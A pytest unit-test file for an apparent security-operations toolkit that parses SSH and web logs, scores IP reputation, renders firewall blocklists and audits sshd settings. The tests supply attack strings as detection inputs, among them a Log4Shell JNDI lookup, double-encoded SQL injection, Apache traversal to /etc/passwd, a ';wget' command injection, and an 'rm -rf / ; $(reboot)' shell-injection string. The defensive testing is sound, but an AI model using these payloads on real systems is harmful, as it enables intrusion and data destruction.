"""Offline unit tests: log parsing, scoring, block safety, sshd audit, skills."""

import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "servers"), str(ROOT / "client")]

import hardening  # noqa: E402
import intel  # noqa: E402
import logparse  # noqa: E402
from skills import SkillRegistry  # noqa: E402

AUTH = (ROOT / "sample_logs" / "auth.log").read_text().splitlines()
WEB = (ROOT / "sample_logs" / "access.log").read_text().splitlines()


def by_ip(result):
    return {f["ip"]: f for f in result["findings"]}


# ------------------------------------------------------------------ auth log
def test_auth_sample_detections():
    r = logparse.analyze_auth_lines(AUTH, year=2026)
    assert r["lines_unparsed"] == 0
    f = by_ip(r)
    assert f["221.1.195.6"]["severity"] == "critical"
    assert "T1078 Valid Accounts" in f["221.1.195.6"]["attack_techniques"]
    assert f["193.95.2.104"]["severity"] == "high"
    assert "T1110.003 Password Spraying" in f["112.17.140.107"]["attack_techniques"]
    assert f["62.84.182.79"]["severity"] == "medium"
    # A typo by an internal admin is not an incident.
    assert f["192.168.1.50"]["severity"] == "info"
    events = [e["event"] for e in r["post_login_activity"]]
    assert "account_created" in events and events.count("sudo") >= 4


def test_brute_force_window():
    lines = [
        f"Dec  6 01:{m:02d}:00 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2" for m in range(0, 60, 6)
    ]
    # 10 failures spread over an hour: never 5 inside 10 minutes.
    f = by_ip(logparse.analyze_auth_lines(lines, threshold=5, window_minutes=10))["1.2.3.4"]
    assert f["max_burst"] == 2 and f["severity"] == "medium"


def test_iso_timestamps_and_ipv6():
    line = "2026-12-06T03:01:00.123456+00:00 h sshd[9]: Failed password for invalid user x from 2a01:4f8::1 port 5 ssh2"
    f = by_ip(logparse.analyze_auth_lines([line] * 6))["2a01:4f8::1"]
    assert f["failed_logins"] == 6 and f["severity"] == "high"


def test_control_characters_are_cleaned():
    line = "Dec  6 01:00:00 h sshd[1]: Failed password for invalid user \x1b[31mevil from 1.2.3.4 port 1 ssh2"
    f = by_ip(logparse.analyze_auth_lines([line]))["1.2.3.4"]
    assert "\x1b" not in f["usernames_tried"][0]


# ------------------------------------------------------------------- web log
def test_web_sample_detections():
    r = logparse.analyze_web_lines(WEB)
    assert r["lines_unparsed"] == 0
    assert set(r["cves_referenced"]) == {"CVE-2021-44228", "CVE-2021-41773", "CVE-2017-9841"}
    f = by_ip(r)
    rules = {d["rule"] for d in f["35.210.89.32"]["detections"]}
    assert {"log4shell", "apache_traversal", "phpunit_rce", "llm_prompt_injection", "malformed_request"} <= rules
    assert f["101.96.193.145"]["severity"] == "critical"  # UNION SELECT answered 200
    assert any(".env" in n for n in f["185.220.101.1"]["notes"])
    assert "198.51.100.2" not in f  # normal visitors are not findings


@pytest.mark.parametrize(
    "request_line,rule",
    [
        ("GET /?q=${${lower:j}${lower:n}di:ldap://x/a} HTTP/1.1", "log4shell"),
        ("GET /?id=1%2520UNION%2520SELECT%25201,2 HTTP/1.1", "sqli"),  # double-encoded
        ("GET /icons/.%%32%65/.%%32%65/etc/passwd HTTP/1.1", "apache_traversal"),
        ("GET /x?c=;wget%20http://a/b HTTP/1.1", "cmd_injection"),
        ("GET /.git/config HTTP/1.1", "sensitive_file"),
    ],
)
def test_web_rules(request_line, rule):
    line = f'5.6.7.8 - - [06/Dec/2026:01:00:00 +0000] "{request_line}" 404 10 "-" "Mozilla/5.0"'
    f = by_ip(logparse.analyze_web_lines([line]))["5.6.7.8"]
    assert rule in {d["rule"] for d in f["detections"]}


def test_benign_request_not_flagged():
    line = '5.6.7.8 - - [06/Dec/2026:01:00:00 +0000] "GET /blog/selecting-a-union-rep HTTP/1.1" 200 10 "-" "Mozilla/5.0"'
    assert logparse.analyze_web_lines([line])["findings"] == []


def test_detect_type_and_evidence():
    assert logparse.detect_log_type(AUTH[:50]) == "auth"
    assert logparse.detect_log_type(WEB[:50]) == "web"
    lines = ["a 1.2.3.4 b", "a 11.2.3.45 b", "a 1.2.3.45 b"]
    assert logparse.evidence_lines(lines, "1.2.3.4") == ["a 1.2.3.4 b"]


# ------------------------------------------------------------------- scoring
def test_score_malicious_multi_source():
    s = intel.score_ip({"classification": "malicious", "noise": True}, {"tags": ["tor"]}, {"pulse_count": 10}, {})
    assert s["score"] == 80 and s["verdict"] == "malicious"


def test_score_benign_override():
    s = intel.score_ip({"classification": "benign", "noise": True, "name": "GoogleBot"}, {}, {"pulse_count": 50}, {})
    assert s["verdict"] == "benign"


def test_score_unknown():
    assert intel.score_ip({"classification": "not_observed"}, {}, {"pulse_count": 0}, {})["verdict"] == "unknown"


def test_kev_epss_priority():
    assert intel.priority({"cveID": "x"}, {"epss": 0.01}).startswith("P1")
    assert intel.priority(None, {"epss": 0.6, "percentile": 0.99}).startswith("P2")
    assert intel.priority(None, {"epss": 0.001, "percentile": 0.1}).startswith("P4")


# ------------------------------------------------------------------ response
def test_block_safety():
    allow = hardening.load_allowlist(None) + [__import__("ipaddress").ip_network("8.8.8.0/24")]
    safe, rejected = hardening.check_block_targets(
        ["221.1.195.6", "221.1.195.6", "10.1.1.1", "8.8.8.8", "1.0.0.0/8", "nonsense", "100.64.0.1"], allow
    )
    assert safe == ["221.1.195.6"]
    reasons = " ".join(r["reason"] for r in rejected)
    assert "allowlist" in reasons and "too broad" in reasons and "private" in reasons


def test_reason_cannot_inject_shell():
    out = hardening.render_blocklist(["221.1.195.6"], "iptables", "x\nrm -rf / ; $(reboot) `id`")
    assert "\nrm -rf" not in out and "$(" not in out and "`" not in out


@pytest.mark.parametrize("fmt", ["nftables", "iptables", "ufw", "fail2ban"])
def test_all_formats_render(fmt):
    out = hardening.render_blocklist(["221.1.195.6", "2a01:4f8::1"], fmt, "test")
    assert "221.1.195.6" in out and "NOT executed" in out


def test_sshd_audit_sample():
    a = hardening.audit_sshd((ROOT / "sample_logs" / "sshd_config").read_text())
    keys = {f["keyword"]: f["severity"] for f in a["findings"]}
    assert keys["PermitRootLogin"] == "high" and keys["PasswordAuthentication"] == "high"
    assert "Ciphers" in keys and "KexAlgorithms" in keys
    dropin = hardening.render_sshd_dropin(a)
    assert "PasswordAuthentication no" in dropin and "PermitRootLogin no" in dropin


def test_sshd_first_value_wins_and_match():
    a = hardening.audit_sshd("PasswordAuthentication no\nPasswordAuthentication yes\nMatch User x\nPermitRootLogin yes\n")
    keys = {f["keyword"] for f in a["findings"]}
    assert "PasswordAuthentication" not in keys and "PermitRootLogin" in keys  # default prohibit-password -> low
    assert a["notes"]


# -------------------------------------------------------------------- skills
def test_skills_discovered_and_confined():
    reg = SkillRegistry(ROOT / "skills")
    assert {"soc-log-triage", "ip-reputation", "blocklist-response"} <= set(reg.skills)
    assert "Step 1" in reg.load_skill("soc-log-triage")
    assert "Executive summary" in reg.read_skill_file("soc-log-triage", "references/report-template.md")
    assert "not a file" in reg.read_skill_file("soc-log-triage", "../../servers/intel.py")


def test_disabled_source(monkeypatch):
    import asyncio
    monkeypatch.setenv("SOC_DISABLED_SOURCES", "greynoise, otx")
    assert intel.sources_status()["greynoise"]["enabled"] is False
    assert asyncio.run(intel.greynoise(None, "1.1.1.1")) == {"enabled": False}
    assert asyncio.run(intel.otx(None, "1.1.1.1")) == {"enabled": False}
